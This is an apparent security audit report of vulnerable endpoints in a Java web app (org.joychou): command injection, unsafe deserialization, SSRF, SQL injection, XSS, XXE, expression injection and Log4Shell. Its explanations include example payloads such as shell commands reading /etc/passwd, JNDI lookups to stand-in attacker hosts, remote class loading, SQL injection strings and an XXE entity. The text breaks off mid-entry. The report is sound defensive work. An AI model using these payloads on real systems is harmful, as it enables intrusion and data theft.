
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI endpoint exposed on all interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: A Java RMI registry is created on the default port 1099 (bound to all network interfaces) with no authentication, TLS, or access control. Any network-reachable client can enumerate and invoke the remote object (`list`/`lookup` on `Hello`). More importantly, unauthenticated RMI registries are a well-known attack surface: clients can send crafted serialized objects, and on JDK versions without the `java.rmi.server` deserialization filters/fixes (pre-JDK 8u121 for registry filtering, and `useLocalHostname`/JEP 290 issues for remote object endpoints), this enables remote code execution via Java deserialization attacks (e.g., ysoserial payloads against the registry or exported remote object). Exposing an RMI endpoint on 0.0.0.0 without `java.rmi.server.hostname` restriction, authentication, or network-level isolation is an insecure configuration.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via unvalidated HTTP parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:25-31`
- **CWE**: CWE-78
- **Evidence**:
```
public String codeInject(String filepath) throws IOException {
    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a `sh -c` command. An attacker requests `/codeinject?filepath=/tmp;cat /etc/passwd` (or uses backticks/`&&`) and executes arbitrary commands with the privileges of the application server. Output is returned in the HTTP response, giving direct command execution and data exfiltration.

### [CRITICAL] OS command injection via Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:42-48`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a `sh -c` command. Sending `Host: ;cat /etc/passwd` (or any attacker-supplied value containing shell metacharacters) yields arbitrary command execution, and the command output is returned in the response.

### [MEDIUM] Defense-in-depth relies solely on blocklist filtering
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-78 (weak mitigation), CWE-184
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) { ... }
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The "secured" endpoint still passes user input into `sh -c` with only a filtering function as protection. Blocklist-based `cmdFilter` implementations are frequently bypassable (encoding tricks, newline injection, tokens not on the list), so any bypass results in arbitrary command execution. Whitelisting or using `ProcessBuilder` argument arrays without a shell would eliminate the risk.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS reflects arbitrary Origin with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-30`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` header directly into `Access-Control-Allow-Origin` and enables `Access-Control-Allow-Credentials: true`. Any attacker-controlled site can make a victim's browser send a credentialed cross-origin request to `/cors/vuln/origin` and read the response (which includes personal data such as name and phone number), enabling cookie-based data theft via cross-origin XHR/fetch with `credentials: "include"`.

### [LOW] Overly permissive wildcard CORS on sensitive data endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:33-37`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: `Access-Control-Allow-Origin: *` lets any website read this endpoint's response (PII: name and phone number). Impact is limited because credentials cannot be combined with a wildcard origin, so unauthenticated PII disclosure is the main concern.

### [MEDIUM] CORS origin set from unvalidated Origin header on authenticated data endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-115`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("Origin");
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
return LoginUtils.getUserInfo2JsonStr(request);
```
- **Explanation**: If `SecurityUtil.checkURL` accepts any suffix/substring match (e.g., a domain-check that fails on subdomains or allows `eviljoychou.org`), an attacker page can reflect a passing origin with `Access-Control-Allow-Credentials: true` and read `LoginUtils.getUserInfo2JsonStr(request)` — the authenticated user's session data — cross-origin. Even without knowing checkURL's exact weakness, returning user info with credentials-enabled CORS based on a custom origin check is a risky pattern worth flagging; a bypass in `checkURL` yields full cross-origin session data theft.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is base64-decoded and passed directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker who can set this cookie can supply a ysoserial CommonsCollections gadget payload to achieve arbitrary remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` on a mapper deserializing untrusted user input enables polymorphic typing, allowing known Jackson gadget chains (e.g., JndiRealmFactory/JNDI injection, TemplatesImpl) to be triggered for RCE. The commented-out payload at line 87 shows a working JNDI attack vector. The `/deserialize/jackson` endpoint accepts the attacker-controlled `payload` parameter directly.

### [HIGH] Unsafe deserialization relies only on blocklist check
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint deserializes attacker-controlled data using a blacklist-based `AntObjectInputStream`. Blacklists are trivially bypassed with gadget classes not on the list (multiple gadget chains exist across libraries beyond commons-collections), so RCE remains possible. A whitelist approach or disabling native deserialization is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization allowing remote code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint passes attacker-controlled POST body directly to `JSON.parseObject` without disabling autoType or specifying a target class. On vulnerable Fastjson versions (e.g., < 1.2.25/1.2.47/1.2.68 depending on bypass), an attacker supplies `{"@type":"com.sun...TemplatesImpl", ...}` (or JNDI-based gadgets like `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/obj"}`) to achieve arbitrary class instantiation and Remote Code Execution. The in-file `main` method itself demonstrates a working TemplatesImpl RCE gadget (line 32-33, spawning Calculator), confirming the vulnerable Fastjson usage pattern. Impact: full server compromise (RCE) via a simple unauthenticated POST request.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal via `getOriginalFilename()` in file upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (and line 92/144)
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is attacker-controlled and may contain `../`. A request uploading a file named `../../etc/cron.d/shell` (or `../../webapps/app/jsp.jsp`) lets the attacker write arbitrary files anywhere the app user has write access (e.g. `singleFileUpload` overwrites `/tmp/../etc/passwd`). The same un-sanitized filename is used at lines 92/144 in `uploadPicture`, and even after all picture checks pass, `Paths.get(UPLOADED_FOLDER + fileName)` writes outside `/tmp`. Impact: arbitrary file overwrite/write leading to RCE (e.g. overwriting cron jobs, SSH keys, or webapp files).

### [MEDIUM] File extension whitelist bypass via null-byte-style suffix handling is not possible, but suffix check occurs after file is written to disk with original name
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90-93`
- **CWE**: CWE-434
- **Evidence**:
```
String Suffix = fileName.substring(fileName.lastIndexOf("."));
...
String filePath = UPLOADED_FOLDER + fileName;
File excelFile = convert(multifile);
```
- **Explanation**: `convert()` writes the raw uploaded content to `/tmp/<original-filename>`-suffix temp files and the final write at line 145 uses the attacker-controlled original filename. Combined with the path traversal above, a file named `../x.jpg` is validated as "image" but written anywhere. Additionally `lastIndexOf(".")` throws `StringIndexOutOfBoundsException` for filenames without a dot, and if the filename contains no dot the checks never run — the file is written before/without full validation of the destination path. Combined impact: unrestricted upload outside the intended directory.

### [LOW] Race condition on shared static temp-file path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36` (`randomFilePath`) / line 132
- **CWE**: CWE-367
- **Evidence**:
```
private static String randomFilePath = "";
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field shared across concurrent requests; a parallel request can delete another user's temp file (or cause the wrong file to be deleted), allowing a checked file to be replaced/deleted inconsistently. Low impact, but a concrete concurrency weakness in the validation flow.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Session cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT authentication cookie is set with `Secure` but without `HttpOnly`. If any XSS exists in the application, JavaScript can read `USER_COOKIE` and exfiltrate the JWT, allowing the attacker to replay it and impersonate the user for its full 1-day lifetime (there is no server-side revocation shown). Setting `cookie.setHttpOnly(true)` mitigates this.

_No other vulnerabilities can be confirmed in this file alone; the actual JWT security (algorithm confusion, signature verification, `alg:none` acceptance) depends entirely on `JwtUtils.generateTokenByJavaJwt` / `getNicknameByJavaJwt`, which are not shown._

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – Remote Code Execution via unsanitized JNDI lookup in Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-502
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: Attacker-controlled request parameter `token` (e.g. `GET /log4j?token=${jndi:ldap://attacker.com/x}`) is passed directly to a Log4j 2 logger. On vulnerable Log4j 2 versions (< 2.15), message lookup is enabled, so `${jndi:ldap://...}` triggers a JNDI lookup that fetches and executes attacker-supplied classes from a malicious LDAP/RMI server, resulting in unauthenticated remote code execution (Log4Shell, CVE-2021-44228). Fix by upgrading Log4j ≥ 2.17.1 or setting `log4j2.formatMsgNoLookups=true`.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-supplied `filepath` parameter is passed directly to `new File(...)` and read with `Files.readAllBytes` without any validation or canonicalization. An attacker can supply `filepath=../../../../../etc/passwd` (as the comment itself demonstrates) or absolute paths like `/etc/passwd` to read arbitrary files on the server, and the file contents are returned base64-encoded in the HTTP response, enabling full arbitrary file read (source code, configuration files with secrets, private keys).

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: `/vuln1` executes attacker-controlled request body as a QLExpress script. QLExpress allows arbitrary Java code, e.g. `new java.net.URLClassLoader([new java.net.URL('http://sb.dog:8888/')]).loadClass('Hello').newInstance()` (as documented in the comment at lines 16-18) or `Runtime.getRuntime().exec("...")`, giving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Unauthenticated OS command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    Process p = run.exec(cmd);
```
- **Explanation**: The user-supplied `cmd` parameter from a GET request is passed directly to `Runtime.exec()`. An attacker sends `GET /rce/runtime/exec?cmd=id` and executes arbitrary OS commands with the application's privileges; output is returned in the HTTP response. No authentication is present on the endpoint.

### [CRITICAL] Unauthenticated OS command injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String cmd = ...
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: Attacker-controlled `cmd` is executed through `/bin/sh -c`, allowing shell metacharacters (`cmd=whoami;cat /etc/passwd`) and full arbitrary command execution, with output reflected in the response. Unauthenticated.

### [CRITICAL] Remote code execution via attacker-controlled script URL loaded in JS engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-918 SSRF vector
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is injected into a `load()` expression evaluated by the Nashorn engine. An attacker hosts a malicious JS file (as documented in the code's own POC, e.g., `java.lang.Runtime.getRuntime().exec(...)`) and passes its URL; the server fetches and executes it — arbitrary RCE plus SSRF (server makes attacker-directed HTTP request). The `jsurl` can also break out of the string literal via `"` to inject arbitrary script inline.

### [CRITICAL] Unsafe SnakeYAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: SnakeYAML `load()` without a safe constructor allows arbitrary Java object instantiation via `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [...]]` gadget, resulting in remote code execution by loading an attacker-hosted JAR (as shown in the endpoint's POC comment). Unauthenticated.

### [CRITICAL] Arbitrary code execution via GroovyShell evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The unauthenticated `content` parameter is evaluated as a Groovy script, e.g. `"id".execute()` or full `Runtime.getRuntime().exec(...)`, giving unauthenticated arbitrary code/command execution on the server.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query executed by `Statement.executeQuery`. An attacker can inject e.g. `?username=' OR '1'='1` to dump all users (including password hashes, which are returned in the response), or use `UNION SELECT`/stacked payloads to extract or modify arbitrary database data.

### [CRITICAL] SQL Injection despite use of PreparedStatement (concatenated query)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The input is concatenated into the SQL string *before* the prepared statement is created, so no parameterization occurs. Injecting `?username=joychou' or 'a'='a` bypasses the WHERE clause and returns all user records with plaintext passwords, identical to a plain `Statement` injection.

### [HIGH] SQL Injection in MyBatis mapper (${} interpolation, vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The mapper (per the documented query `select * from users where username = 'joychou' or '1'='1'`) interpolates the raw parameter into the SQL (MyBatis `${}`), so `?username=joychou' or '1'='1` returns every user row including password hashes — full data disclosure and potential further injection (UNION, subqueries).

### [HIGH] SQL Injection in MyBatis LIKE query (${} interpolation, vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The parameter is concatenated into a LIKE clause (`'%joychou' or '1'='1%'`), allowing boolean-based injection to return all rows with passwords, or UNION-based extraction of arbitrary table data.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated directly into an `ORDER BY` clause (demonstrated by `?sort=id desc--`), where parameterization is impossible in this form. An attacker can terminate the query with `--` and append arbitrary SQL such as `UNION SELECT ...` or stacked/subquery payloads, leading to full data disclosure or, depending on driver settings, data modification.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] SSRF via user-controlled URL with no validation (URLConnection)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker-supplied `url` is fetched server-side with no scheme/IP checks. `file:///etc/passwd`, `http://169.254.169.254/...` (cloud metadata), or internal hosts can be accessed; response body is returned to the attacker, enabling data exfiltration and internal port scanning.

### [HIGH] SSRF via HttpURLConnection without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No scheme whitelist or SSRF hook; redirects are followed by default, so an attacker can bounce from an allowed external URL to internal resources.

### [HIGH] SSRF with arbitrary protocol (file://, jar://) via openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
inputStream = u.openStream(); // send request
```
- **Explanation**: `URL.openStream()` supports `file`, `jar`, `ftp` etc. An attacker reads local files (`file:///etc/passwd`) streamed into the HTTP response. No SSRF hook or protocol restriction is applied.

### [HIGH] SSRF via HttpAsyncClients without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: User-controlled URL fetched with no checks and redirects followed; usable to reach internal services and read responses.

### [HIGH] SSRF via RestTemplate with redirects enabled
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (ban-redirects variant), this fetches arbitrary URLs following redirects; attacker can target internal endpoints (e.g., metadata service, admin APIs) and read responses.

### [HIGH] SSRF via Hutool HttpUtil.get
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Fully attacker-controlled URL is fetched server-side with no validation; internal network access and response disclosure.

### [MEDIUM] DNS rebinding bypass of SSRF check (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-350
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated by DNS resolution, then fetched separately — two resolutions occur. Setting negative TTL to 0 enables rebinding: first resolve to a public IP (passes check), then rebind to `127.0.0.1`/internal IP for the actual request, bypassing the filter.

### [LOW] Header injection via unvalidated filename in Content-Disposition
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: Filename derives from the attacker-controlled URL; if not sanitized, CRLF or header-splitting characters may be injected into the response header (subject to container filtering), enabling cache poisoning/XSS via injected headers.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated `template` request parameter is passed directly as the Velocity template to `Velocity.evaluate()`. An attacker can inject Velocity directives and reflection (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime")...exec(...)`) to execute arbitrary OS commands on the server, resulting in full remote code execution. The endpoint requires no authentication or authorization.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via user-controlled input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (also CWE-95)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The HTTP parameter `value` is parsed and evaluated as a SpEL expression with a default (fully privileged) evaluation context. An attacker can send e.g. `T(java.lang.Runtime).getRuntime().exec("...")` or `T(java.lang.ProcessBuilder)` payloads to achieve unauthenticated remote code execution on the server.

### [CRITICAL] SpEL Template Injection in vuln2 endpoint
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: Although a `TemplateParserContext` is used, the attacker fully controls the template string, so they can supply `#{T(java.lang.Runtime).getRuntime().exec('...')}`. Evaluation with the permissive `StandardEvaluationContext` (allows type references, constructors, method invocation) results in unauthenticated remote code execution.

_No vulnerabilities found._ (in `spel_sec` — `SimpleEvaluationContext.forReadOnlyDataBinding()` blocks type references and method invocation on arbitrary types; the `main` method is not reachable via HTTP.)

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via `redirect:` view name
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```java
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-controlled `url` parameter is concatenated directly into a Spring `redirect:` view name with no validation. An attacker can supply an absolute URL (e.g., `?url=http://evil.com`) causing the server to issue a redirect to an attacker-controlled site, enabling phishing, OAuth token theft via redirect_uri flows, and malware delivery while the victim trusts the legitimate domain.

### [HIGH] Open redirect via `Location` header injection
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43-45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `Location` header is set directly from user input. An attacker crafts a link like `/urlRedirect/setHeader?url=http://evil.com`; the 301 response sends the victim to the attacker's site. Because the status is 301 (permanent), browsers/crawlers may cache it, amplifying the impact.

### [HIGH] Open redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:55-56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `HttpServletResponse.sendRedirect()` is called with unsanitized, attacker-controlled input. Any absolute URL supplied via the `url` parameter triggers a 302 redirect to an external host, enabling phishing and trust-based attacks leveraging the legitimate domain. Note the secured variant (`sendRedirect/sec`) exists, but this endpoint remains exposed.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded user input
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body with `Content-Type: text/html` (Spring's default for `@ResponseBody` returning String). An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and induce a victim to visit it; the injected script executes in the context of the application origin, enabling cookie theft, session hijacking, or phishing.

### [HIGH] Stored XSS via attacker-controlled cookie reflected unencoded
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44, 57-58`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `/xss/stored/store` endpoint stores arbitrary user input in a cookie, and `/xss/stored/show` returns the cookie value directly into the HTML response without encoding. An attacker can set a malicious cookie value (e.g., via `/xss/stored/store?xss=<script>...</script>` or by setting the cookie client-side on the same domain) so that any victim visiting `/xss/stored/show` executes the payload — a persistent XSS surviving page reloads. Impact includes session hijacking and credential theft within the application's origin.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream insecure deserialization RCE via AnyTypePermission
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary class instantiation. An attacker can POST a gadget-chain XML payload (e.g., via `EventHandler`, `ProcessBuilder`-based converters, or image lookup gadgets depending on the classpath) to achieve remote code execution, affecting even patched XStream versions (≥1.4.11) because the blanket permission explicitly disables the security framework. Impact: full server compromise.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity injection in xmlReader/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: Attacker-supplied POST body is parsed by a default `XMLReader` with external entities enabled, allowing `<!ENTITY xxe SYSTEM "file:///etc/passwd">` (or http:// for SSRF) to read local files. Parsed data is not directly echoed, but error messages/exceptions (returned as `EXCEPT` only here) and out-of-band (FTP/HTTP) channels allow exfiltration.

### [HIGH] XML External Entity injection in SAXBuilder/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: JDOM2 `SAXBuilder` with default settings parses attacker XML with external entities enabled; enables local file read / SSRF via OOB channels.

### [HIGH] XML External Entity injection in SAXReader/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` without hardened features parses external entities from user-controlled XML → file disclosure/SSRF.

### [HIGH] XML External Entity injection in SAXParser/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());
```
- **Explanation**: Default `SAXParserFactory` does not disable DTDs/external entities; attacker XML can read local files or perform SSRF.

### [HIGH] XML External Entity injection in Digester/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester parses attacker XML with default (unsafe) parser settings, allowing entity expansion to read files / SSRF.

### [HIGH] XML External Entity injection with direct response echo in DocumentBuilder/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
